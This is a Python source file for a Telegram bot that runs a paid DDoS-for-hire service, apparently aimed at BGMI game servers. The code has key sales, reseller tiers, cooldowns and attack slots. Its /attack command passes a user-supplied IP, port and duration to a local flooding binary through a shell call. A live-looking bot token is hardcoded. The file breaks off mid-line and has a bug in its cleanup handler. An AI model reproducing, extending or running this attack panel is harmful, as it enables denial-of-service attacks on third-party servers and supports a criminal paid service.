import logging
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters
import datetime
import random
import string
import asyncio
import re
import time
import subprocess
import os

# ==================== CONFIGURATION ====================

# Bot Configuration
BOT_TOKEN = "8795625111:AAEoL3-i185zJS9sIFstfQIDs_42GcjkOik"
OWNER_ID = 6772525821

# ==================== DATABASES ====================

users_db = {}
keys_db = {}
groups_db = {}
attack_logs = []
active_attacks = {}
broadcast_users = set()
user_attack_status = {}
user_last_attack_time = {}
user_plans = {}
resellers_db = {}
admins_db = {OWNER_ID: True}
banned_users = {}
pending_screenshots = {}
broadcast_history = []
binary_files_db = {}
bot_start_time = time.time()
running_processes = []

# ==================== SETTINGS ====================

MAX_GROUP_ATTACK_TIME = 500
MAX_PRIVATE_ATTACK_TIME = 500
MAX_GROUP_ATTACKS = 2
BASE_COOLDOWN = 20
PRIVATE_COOLDOWN = 30
GROUP_COOLDOWN = 60
maintenance_mode = False
maintenance_msg = "🔧 Bot is under maintenance. Please try again later."
group_maintenance_mode = False

# ==================== LOGGING ====================

logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ==================== HELPER FUNCTIONS ====================

def generate_key(prefix=None, length=10):
    chars = string.ascii_uppercase + string.digits
    random_part = ''.join(random.choice(chars) for _ in range(length))
    if prefix:
        return f"{prefix}-{random_part}"
    return random_part

def get_clean_username(username):
    if not username:
        return "user"
    if username.startswith("@"):
        return username[1:]
    return username

def is_owner(user_id):
    return user_id == OWNER_ID or user_id in admins_db

def is_reseller(user_id):
    return user_id in resellers_db

def is_banned(user_id):
    return user_id in banned_users

def is_approved_group(chat_id):
    return groups_db.get(chat_id, False)

def parse_time_duration(time_str):
    time_map = {'d': 86400, 'h': 3600}
    match = re.match(r'^(\d+)([dh])$', time_str.lower())
    if not match:
        return None
    value, unit = match.groups()
    return int(value) * time_map.get(unit, 1)

def format_time_duration(seconds):
    days = seconds // 86400
    hours = (seconds % 86400) // 3600
    parts = []
    if days > 0:
        parts.append(f"{days}d")
    if hours > 0:
        parts.append(f"{hours}h")
    return " ".join(parts) if parts else "0h"

def format_time_left(seconds):
    days = seconds // 86400
    hours = (seconds % 86400) // 3600
    minutes = (seconds % 3600) // 60
    secs = seconds % 60
    parts = []
    if days > 0:
        parts.append(f"{days}d")
    if hours > 0:
        parts.append(f"{hours}h")
    if minutes > 0 and days == 0:
        parts.append(f"{minutes}m")
    if secs > 0 and days == 0 and hours == 0:
        parts.append(f"{secs}s")
    return " ".join(parts) if parts else "0s"

def format_uptime(seconds):
    days = seconds // 86400
    hours = (seconds % 86400) // 3600
    minutes = (seconds % 3600) // 60
    secs = seconds % 60
    parts = []
    if days > 0:
        parts.append(f"{days}d")
    if hours > 0:
        parts.append(f"{hours}h")
    if minutes > 0:
        parts.append(f"{minutes}m")
    if secs > 0:
        parts.append(f"{secs}s")
    return " ".join(parts) if parts else "0s"

def save_key(key, duration_seconds, generated_by):
    keys_db[key] = {
        'duration': duration_seconds,
        'duration_readable': format_time_duration(duration_seconds),
        'generated_by': generated_by,
        'generated_at': datetime.datetime.now(),
        'used_by': None,
        'used_at': None,
        'is_valid': True
    }

def get_active_attack_count(chat_id):
    if chat_id not in active_attacks:
        return 0
    current_time = time.time()
    count = 0
    for attack in active_attacks[chat_id]:
        if attack['end_time'] > current_time:
            count += 1
    return count

def get_total_active_attacks():
    total = 0
    current_time = time.time()
    for attacks in active_attacks.values():
        for attack in attacks:
            if attack['end_time'] > current_time:
                total += 1
    return total

def get_active_groups():
    active = 0
    current_time = time.time()
    for chat_id, attacks in active_attacks.items():
        if chat_id < 0:
            for attack in attacks:
                if attack['end_time'] > current_time:
                    active += 1
                    break
    return active

def get_private_users_count():
    return sum(1 for uid in broadcast_users if uid > 0)

def cleanup_old_attacks(chat_id):
    if chat_id not in active_attacks:
        return
    current_time = time.time()
    active_attacks[chat_id] = [a for a in active_attacks[chat_id] if a['end_time'] > current_time]

def calculate_cooldown(attack_time, is_private=True):
    extra = attack_time // 10
    base = PRIVATE_COOLDOWN if is_private else GROUP_COOLDOWN
    total = base + extra
    return min(total, 120)

def check_cooldown(user_id, is_private=True):
    if user_id not in user_last_attack_time:
        return True, 0
    last = user_last_attack_time[user_id]
    duration = user_last_attack_time.get(f"{user_id}_duration", 60)
    cooldown = calculate_cooldown(duration, is_private)
    passed = time.time() - last
    if passed < cooldown:
        return False, int(cooldown - passed)
    return True, 0

def get_progress_bar(percentage, length=20):
    filled = int(length * percentage / 100)
    return "█" * filled + "▒" * (length - filled)

def can_attack_in_group(chat_id):
    if group_maintenance_mode:
        return False
    if chat_id not in active_attacks:
        return True
    current_time = time.time()
    active = sum(1 for a in active_attacks[chat_id] if a['end_time'] > current_time)
    return active < MAX_GROUP_ATTACKS

async def check_maintenance(update):
    if maintenance_mode:
        await update.message.reply_text(maintenance_msg)
        return True
    return False

async def check_ban(update):
    user_id = update.effective_user.id
    if is_banned(user_id):
        ban_info = banned_users[user_id]
        await update.message.reply_text(
            f"🔨 You are banned from using this bot!\n\n"
            f"👤 User: @{ban_info.get('username', 'Unknown')}\n"
            f"🆔 ID: {user_id}\n"
            f"📝 Reason: {ban_info.get('reason', 'No reason')}\n"
            f"👮 Banned By: @{ban_info.get('banned_by', 'Unknown')}\n"
            f"📅 Date: {ban_info.get('date', 'Unknown')}"
        )
        return True
    return False

# ==================== ATTACK FUNCTIONS ====================

async def run_attack(target_ip, target_port, duration):
    command = f"./rkk {target_ip} {target_port} {duration} 400"
    try:
        process = await asyncio.create_subprocess_shell(
            command,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE
        )
        running_processes.append(process)
        await process.communicate()
        if process in running_processes:
            running_processes.remove(process)
        return True
    except Exception as e:
        logger.error(f"Attack failed: {e}")
        return False

# ==================== USER COMMANDS ====================

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    user = update.effective_user
    user_id = user.id
    chat_type = update.effective_chat.type
    first_name = user.first_name
    
    broadcast_users.add(user_id)
    if user_id not in users_db:
        users_db[user_id] = {'username': user.username, 'first_name': first_name, 'last_seen': datetime.datetime.now()}
    
    if chat_type == 'private':
        msg = f"""
👋 Welcome, {first_name}!

🔐 Commands:
• /start - Start the bot
• /help - Show this menu
• /redeem <key> - Redeem a key
• /attack <ip> <port> <time> - Start an attack
• /status - show active attack
• /ping - check bot status
• /getid - Get your user ID
• /keyinfo - Check your key details
"""
    else:
        msg = f"""
👋 Welcome, {first_name}!

【 GROUP COMMANDS 】
🔐 Commands:
• /start - Start the bot
• /help - Show this menu
• /redeem <key> - Redeem a key
• /attack <ip> <port> <time> - Start an attack
• /status - show active attack
• /ping - check bot status
• /getid - Get your user ID
• /keyinfo - Check your key details
"""
    
    await update.message.reply_text(msg, parse_mode='Markdown')

async def help_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    chat_type = update.effective_chat.type
    first_name = update.effective_user.first_name
    user_id = update.effective_user.id
    
    if chat_type == 'private':
        if is_reseller(user_id):
            msg = f"""
💼 RESELLER PANEL

🆔 ID:
• /id - Get your ID
• /ping - Check bot status

🔑 KEY GENERATION:
• /gen <duration> <count> - Generate keys
  Durations: 1d, 3d, 7d, 30d, 60d

🚀 ATTACK:
• /start - Start the bot
• /help - Show this menu
• /redeem <key> - Redeem a key
• /attack <ip> <port> <time> - Start an attack
• /status - Show active attack
• /ping - Check bot status
• /getid - Get your user ID
• /keyinfo - Check your key details
"""
        elif is_owner(user_id):
            msg = """
╔════════════════════════════════════════╗
║           👑 ADMIN PANEL               ║
╚════════════════════════════════════════╝

👥 USER MANAGEMENT:
• /users_list - List all users
• /list_reseller - List all resellers
• /activegroup - Show active groups
• /add_group <id> <days> <max> <cd> - Add group
• /removegroup <id> - Remove group
• /add_reseller <userid> - Add reseller
• /remove_reseller <userid> - Remove reseller

🔑 KEY MANAGEMENT:
• /gen <prefix> <duration> <count> - Generate key
• /remove_key <key> - Remove key
• /key_stats - All key stats

⚙️ SETTINGS:
• /maintenance <on/off> <msg> - Bot maintenance mode
• /group_cooldown <id> <seconds> - Set group cooldown
• /private_cooldown <seconds> - Set private cooldown
• /setgrp_attacktime <seconds> - Set max group attack time
• /set_groupmax <id> <number> - Set max group attacks
• /set_attacktime <seconds> - Set max private attack time

📢 BROADCAST:
• /broadcast <message> - Broadcast message
• /totalbroadcast - Show broadcast history

🔨 BAN SYSTEM:
• /ban <userid> <reason> - Ban a user
• /unban <userid> - Unban a user
• /banned_list - List banned users
"""
        else:
            msg = """
💡 HELP ACCESS 💡

🔐 Commands:
• /start - Start the bot
• /help - Show this menu
• /redeem <key> - Redeem a key
• /attack <ip> <port> <time> - Start an attack
• /status - show active attack
• /ping - check bot status
• /getid - Get your user ID
• /keyinfo - Check your key details
"""
    else:
        msg = f"""
👋 Welcome, {first_name}!

【 GROUP COMMANDS 】
🔐 Commands:
• /start - Start the bot
• /help - Show this menu
• /redeem <key> - Redeem a key
• /attack <ip> <port> <time> - Start an attack
• /status - show active attack
• /ping - check bot status
• /getid - Get your user ID
• /keyinfo - Check your key details
"""
    
    await update.message.reply_text(msg, parse_mode='Markdown')

async def ping(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    start = time.time()
    msg = await update.message.reply_text("🏓 Pinging...")
    latency = int((time.time() - start) * 1000)
    uptime = int(time.time() - bot_start_time)
    
    ping_msg = f"""🏓 Pong!

• Response Time: {latency}ms
• Bot Status: 🟢 Online
• Private Users: {get_private_users_count()}
• Active Groups: {get_active_groups()}
• Maintenance Mode: {'✅ Disabled' if not maintenance_mode else '🔴 Enabled'}
• Uptime: {format_uptime(uptime)}"""
    
    await msg.edit_text(ping_msg, parse_mode='Markdown')

async def getid(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    user_id = update.effective_user.id
    await update.message.reply_text(f"👤 Your User ID: `{user_id}`", parse_mode='Markdown')

async def keyinfo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    user_id = update.effective_user.id
    username = update.effective_user.username or "No username"
    
    if user_id not in user_plans:
        await update.message.reply_text("❌ You don't have a key!")
        return
    
    data = user_plans[user_id]
    now = datetime.datetime.now()
    expiry = data['expiry_date']
    
    if now > expiry:
        del user_plans[user_id]
        await update.message.reply_text("❌ Your key has expired!")
        return
    
    remaining = expiry - now
    remaining_days = remaining.days
    remaining_hours = remaining.seconds // 3600
    
    key_msg = f"""📋 KEY INFO
👤 Username: @{username}
🆔 User ID: {user_id}
🔑 Key: {data.get('key', 'BGMI-KEY')}
✅ Status: Active
⏱️ Duration: {data['plan']}
📅 Expires: {expiry.strftime('%Y-%m-%d')}
⏳ Time left: {remaining_days}d {remaining_hours}h"""
    
    await update.message.reply_text(key_msg, parse_mode='Markdown')

async def redeem(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    chat_type = update.effective_chat.type
    if chat_type != 'private':
        await update.message.reply_text("❌ Redeem codes can only be used in private chat.")
        return
    
    user_id = update.effective_user.id
    
    if not context.args:
        await update.message.reply_text("⚠️ Usage: /redeem <key>")
        return
    
    key = context.args[0]
    
    if key not in keys_db:
        await update.message.reply_text("❌ Invalid or expired key!")
        return
    
    key_data = keys_db[key]
    
    if not key_data['is_valid']:
        await update.message.reply_text("❌ Invalid or expired key!")
        return
    
    if key_data['used_by'] is not None:
        await update.message.reply_text("❌ This key has already been redeemed!")
        return
    
    key_data['used_by'] = user_id
    key_data['used_at'] = datetime.datetime.now()
    key_data['is_valid'] = False
    
    expiry_date = datetime.datetime.now() + datetime.timedelta(seconds=key_data['duration'])
    
    generated_by = key_data['generated_by']
    duration_readable = key_data['duration_readable']
    
    # Determine duration text for display
    if generated_by == OWNER_ID:
        if key.startswith("TRAIL-"):
            duration_text = f"{duration_readable} (Owner Trail)"
        else:
            duration_text = f"{duration_readable} (Owner BGMI)"
    else:
        reseller_username = get_clean_username(users_db.get(generated_by, {}).get('username', 'unknown'))
        if key.startswith("TRAIL-"):
            duration_text = f"{duration_readable} (Reseller Trail)"
        else:
            duration_text = f"{duration_readable} (Reseller {reseller_username})"
    
    user_plans[user_id] = {
        'plan': duration_readable,
        'expiry_date': expiry_date,
        'attack_count': 0,
        'key': key
    }
    
    # Calculate time left
    remaining = expiry_date - datetime.datetime.now()
    time_left = format_time_left(remaining.total_seconds())
    
    await update.message.reply_text(
        f"✅ Key Redeemed!\n\n"
        f"🔑 Key: `{key}`\n"
        f"⏰ Duration: {duration_text}\n"
        f"⏳ Time Left: {time_left}",
        parse_mode='Markdown'
    )

async def attack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    chat_type = update.effective_chat.type
    
    # Check if user has valid key
    if user_id not in user_plans:
        await update.message.reply_text("❌ You do not have a valid key!\n\n🔑 Contact the reseller or owner to purchase a key.")
        return
    
    now = datetime.datetime.now()
    if now > user_plans[user_id]['expiry_date']:
        del user_plans[user_id]
        await update.message.reply_text("❌ You do not have a valid key!\n\n🔑 Contact the reseller or owner to purchase a key.")
        return
    
    # Check if already in attack
    if user_attack_status.get(user_id, False):
        if chat_type in ['group', 'supergroup']:
            await update.message.reply_text("❌ You already have an attack in progress!\n\nCheck with /status.")
        else:
            await update.message.reply_text("⚠️ You already have an attack in progress! Please wait for it to finish.")
        return
    
    # Check cooldown
    is_private = chat_type == 'private'
    can_attack, remaining = check_cooldown(user_id, is_private)
    if not can_attack:
        await update.message.reply_text(f"⏳ Cooldown active! Please Wait: {remaining}s")
        return
    
    # Check arguments
    if len(context.args) != 3:
        await update.message.reply_text("⚠️ Usage: /attack <ip> <port> <duration>")
        return
    
    ip, port, duration = context.args
    
    # Validate IP
    if not re.match(r'^(\d{1,3}\.){3}\d{1,3}$', ip):
        await update.message.reply_text("❌ Invalid IP address format!")
        return
    
    # Validate port
    try:
        port = int(port)
        if port < 1 or port > 65535:
            raise ValueError
    except:
        await update.message.reply_text("❌ Invalid port number (must be 1-65535)")
        return
    
    # Check if port already under attack in this chat
    for attack_info in active_attacks.get(chat_id, []):
        if attack_info['port'] == port and attack_info['end_time'] > time.time():
            await update.message.reply_text(f"❌ Port {port} is already being attacked.")
            return
    
    # Validate duration
    try:
        attack_time = int(duration)
        if attack_time <= 0:
            await update.message.reply_text("❌ Attack duration must be positive!")
            return
        
        max_time = MAX_GROUP_ATTACK_TIME if chat_type in ['group', 'supergroup'] else MAX_PRIVATE_ATTACK_TIME
        if attack_time > max_time:
            if chat_type in ['group', 'supergroup']:
                await update.message.reply_text(f"❌ Group max time is {max_time}!")
            else:
                await update.message.reply_text(f"❌ Private max time is {max_time}!")
            return
    except:
        await update.message.reply_text("❌ Invalid duration! Please enter a number.")
        return
    
    # Group checks
    if chat_type in ['group', 'supergroup']:
        if group_maintenance_mode:
            await update.message.reply_text("🔧 Group attacks are currently under maintenance. Please try again later.")
            return
        if not is_approved_group(chat_id):
            await update.message.reply_text("💡 UNAUTHORIZED GROUP 💡\n\n⏳ Please wait owner/admin active this group!")
            return
        if not can_attack_in_group(chat_id):
            active_count = get_active_attack_count(chat_id)
            await update.message.reply_text(f"❌ Maximum concurrent attacks reached in this group! ({active_count}/{MAX_GROUP_ATTACKS})\n\nPlease wait for an attack to finish.")
            return
    
    # Check if user has pending screenshot
    if chat_type in ['group', 'supergroup'] and user_id in pending_screenshots:
        await update.message.reply_text("❌ Send the screenshot first!\n\n📸 Send the screenshot of your previous attack to this group, only then will you be able to launch the next attack.")
        return
    
    # Update stats
    user_plans[user_id]['attack_count'] = user_plans[user_id].get('attack_count', 0) + 1
    
    user_last_attack_time[user_id] = time.time()
    user_last_attack_time[f"{user_id}_duration"] = attack_time
    
    # Track attack
    end_time = time.time() + attack_time
    attack_info = {
        'user_id': user_id,
        'ip': ip,
        'port': port,
        'time': attack_time,
        'end_time': end_time,
        'start_time': time.time()
    }
    
    if chat_id not in active_attacks:
        active_attacks[chat_id] = []
    active_attacks[chat_id].append(attack_info)
    user_attack_status[user_id] = True
    
    location = "Group" if chat_type in ['group', 'supergroup'] else "Private"
    cooldown = calculate_cooldown(attack_time, is_private)
    executions = user_plans[user_id].get('attack_count', 1)
    
    if chat_type in ['group', 'supergroup']:
        pending_screenshots[user_id] = {'target': f"{ip}:{port}", 'duration': attack_time}
        await update.message.reply_text(
            f"""🚀 Attack Started!
🎯 Target: {ip}
🔌 Port: {port}
⏱ Time: {attack_time}s
📡 Executions: {executions}
🛠 Method: game
📍 Location: {location}
⏳ Cooldown: {cooldown}s after attack""",
            parse_mode='Markdown'
        )
        asyncio.create_task(run_attack_and_cleanup(chat_id, ip, port, attack_time, user_id))
    else:
        await update.message.reply_text(
            f"""🚀 Attack Started!
🎯 Target: {ip}
🔌 Port: {port}
⏱ Time: {attack_time}s
📡 Executions: {executions}
📍 Location: {location}
⏳ Cooldown: {cooldown}s after attack""",
            parse_mode='Markdown'
        )
        asyncio.create_task(run_attack_and_cleanup(chat_id, ip, port, attack_time, user_id, private=True))

async def run_attack_and_cleanup(chat_id, ip, port, duration, user_id, private=False):
    try:
        await run_attack(ip, port, duration)
        cooldown = calculate_cooldown(duration, private)
        
        if chat_id:
            if private:
                await context.bot.send_message(
                    chat_id=chat_id,
                    text=f"""✅ Attack Complete!

🎯 Target: {ip}:{port}
⏱️ Duration: {duration} seconds

⏳ Cooldown left: {cooldown} seconds""",
                    parse_mode='Markdown'
                )
            else:
                await context.bot.send_message(
                    chat_id=chat_id,
                    text=f"""✅ Attack Complete!

🎯 Target: {ip}:{port}
⏰ Duration: {duration} seconds

📸 Now, send a screenshot/photo as feedback in this group.

You will not be able to launch the next attack until the screenshot is sent.""",
                    parse_mode='Markdown'
                )
    except Exception as e:
        logger.error(f"Attack cleanup error: {e}")
    finally:
        user_attack_status[user_id] = False
        if chat_id in active_attacks:
            active_attacks[chat_id] = [a for a in active_attacks[chat_id] if a.get('user_id') != user_id]

async def handle_photo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    chat_type = update.effective_chat.type
    
    if chat_type not in ['group', 'supergroup']:
        return
    
    user_id = update.effective_user.id
    if user_id in pending_screenshots:
        pending_screenshots.pop(user_id)

async def status(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    user_id = update.effective_user.id
    chat_id = update.effective_chat.id
    chat_type = update.effective_chat.type
    
    # Check if user has key
    if user_id not in user_plans:
        await update.message.reply_text("❌ Buy the key first!")
        return
    
    now = datetime.datetime.now()
    if now > user_plans[user_id]['expiry_date']:
        await update.message.reply_text("❌ Buy the key first!")
        return
    
    cleanup_old_attacks(chat_id)
    active_count = get_active_attack_count(chat_id)
    
    if chat_type in ['group', 'supergroup']:
        if active_count == 0:
            msg = f"""╔══════════════════════════╗
║  🔥 𝗔𝗧𝗧𝗔𝗖𝗞 𝗦𝗧𝗔𝗧𝗨𝗦  🔥       ║
╠══════════════════════════╣
║  📊 Total Active: 0        ║
╚══════════════════════════╝

💤 No active attack

⚙️ Group Max Time: {MAX_GROUP_ATTACK_TIME}s
⏳ Group Cooldown: {GROUP_COOLDOWN}s"""
        else:
            current_time = time.time()
            msg = f"""╔══════════════════════════╗
║  🔥 𝗔𝗧𝗧𝗔𝗖𝗞 𝗦𝗧𝗔𝗧𝗨𝗦  🔥       ║
╠══════════════════════════╣
║  📊 Total Active: {active_count}        ║
╚══════════════════════════╝\n"""
            
            for attack in active_attacks.get(chat_id, []):
                if attack['end_time'] > current_time:
                    remaining = int(attack['end_time'] - current_time)
                    total = attack['time']
                    elapsed = total - remaining
                    percent = int((elapsed / total) * 100)
                    bar = get_progress_bar(percent)
                    msg += f"""
┌─────────────────────────┐
│ 🎯 {attack['ip']}:{attack['port']}
│ ⏱️ {remaining}s remaining
│ {bar} {percent}%
└─────────────────────────┘"""
            
            msg += f"""
┌─────── SLOT STATUS ───────┐
│ 📌 Free Slots: {MAX_GROUP_ATTACKS - active_count}/{MAX_GROUP_ATTACKS}        │
│ 🚀 Used Slots: {active_count}/{MAX_GROUP_ATTACKS}        │
└──────────────────────────┘

⚙️ Group Max Time: {MAX_GROUP_ATTACK_TIME}s
⏳ Group Cooldown: {GROUP_COOLDOWN}s"""
    else:
        if active_count == 0:
            msg = f"""╔══════════════════════════╗
║  🔥 𝗔𝗧𝗧𝗔𝗖𝗞 𝗦𝗧𝗔𝗧𝗨𝗦  🔥       ║
╠══════════════════════════╣
║  📊 Total Active: 0        ║
╚══════════════════════════╝

💤 No active attack

⚙️ Private Max Time: {MAX_PRIVATE_ATTACK_TIME}s
⏳ Private Cooldown: {PRIVATE_COOLDOWN}s"""
        else:
            current_time = time.time()
            msg = f"""╔══════════════════════════╗
║  🔥 𝗔𝗧𝗧𝗔𝗖𝗞 𝗦𝗧𝗔𝗧𝗨𝗦  🔥       ║
╠══════════════════════════╣
║  📊 Total Active: {active_count}        ║
╚══════════════════════════╝\n"""
            
            for attack in active_attacks.get(chat_id, []):
                if attack['end_time'] > current_time:
                    remaining = int(attack['end_time'] - current_time)
                    total = attack['time']
                    elapsed = total - remaining
                    percent = int((elapsed / total) * 100)
                    bar = get_progress_bar(percent)
                    msg += f"""
┌─────────────────────────┐
│ 🎯 {attack['ip']}:{attack['port']}
│ ⏱️ {remaining}s remaining
│ {bar} {percent}%
└─────────────────────────┘"""
            
            msg += f"""
⚙️ Private Max Time: {MAX_PRIVATE_ATTACK_TIME}s
⏳ Private Cooldown: {PRIVATE_COOLDOWN}s"""
    
    await update.message.reply_text(msg, parse_mode='Markdown')

# ==================== RESELLER COMMANDS (UPDATED - NO PRICE) ====================

async def gen(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await check_maintenance(update) or await check_ban(update):
        return
    
    user_id = update.effective_user.id
    
    # Check if user is owner or reseller
    if not is_owner(user_id) and not is_reseller(user_id):
        await update.message.reply_text("❌ Only the owner/reseller can use this command!")
        return
    
    # OWNER: /gen <prefix> <duration> <count>
    # RESELLER: /gen <duration> <count>
    
    if len(context.args) == 3 and is_owner(user_id):
        # Owner mode
        prefix = context.args[0]
        duration_str = context.args[1]
        try:
            count = int(context.args[2])
        except:
            await update.message.reply_text("❌ Count must be a number!")
            return
        
        if count < 1 or count > 100:
            await update.message.reply_text("❌ Quantity must be between 1 and 100")
            return
        
        duration_seconds = parse_time_duration(duration_str)
        if not duration_seconds:
            await update.message.reply_text("❌ Invalid duration! Use: 1d, 3d, 7d, 30d, 60d")
            return
        
        # Check if trail key (TRAIL prefix)
        if prefix.upper() == "TRAIL":
            trail_hours = int(duration_str)
            if trail_hours not in [1, 2, 6, 12, 24]:
                await update.message.reply_text("❌ Invalid hours! Use: 1, 2, 6, 12, 24")
                return
            
            trail_seconds = trail_hours * 3600
            keys = []
            for _ in range(count):
                key = generate_key(prefix=f"TRAIL-OWNER", length=8)
                save_key(key, trail_seconds, user_id)
                keys.append(key)
            
            if count == 1:
                await update.message.reply_text(
                    f"✅ Trail Key Generated!\n\n🔑 Key: `{keys[0]}`\n⏰ Duration: {trail_hours} Hour",
                    parse_mode='Markdown'
                )
            else:
                keys_list = "\n".join([f"• `{k}`" for k in keys])
                await update.message.reply_text(
                    f"✅ {count} Trail Keys Generated!\n\n🔑 Keys:\n{keys_list}\n\n⏰ Duration: {trail_hours} Hour",
                    parse_mode='Markdown'
                )
        else:
            # Normal BGMI key
            keys = []
            for _ in range(count):
                key = generate_key(prefix=prefix, length=8)
                save_key(key, duration_seconds, user_id)
                keys.append(key)
            
            if count == 1:
                await update.message.reply_text(
                    f"✅ Key Generated!\n\n🔑 Key: `{keys[0]}`\n⏰ Duration: {format_time_duration(duration_seconds)}",
                    parse_mode='Mark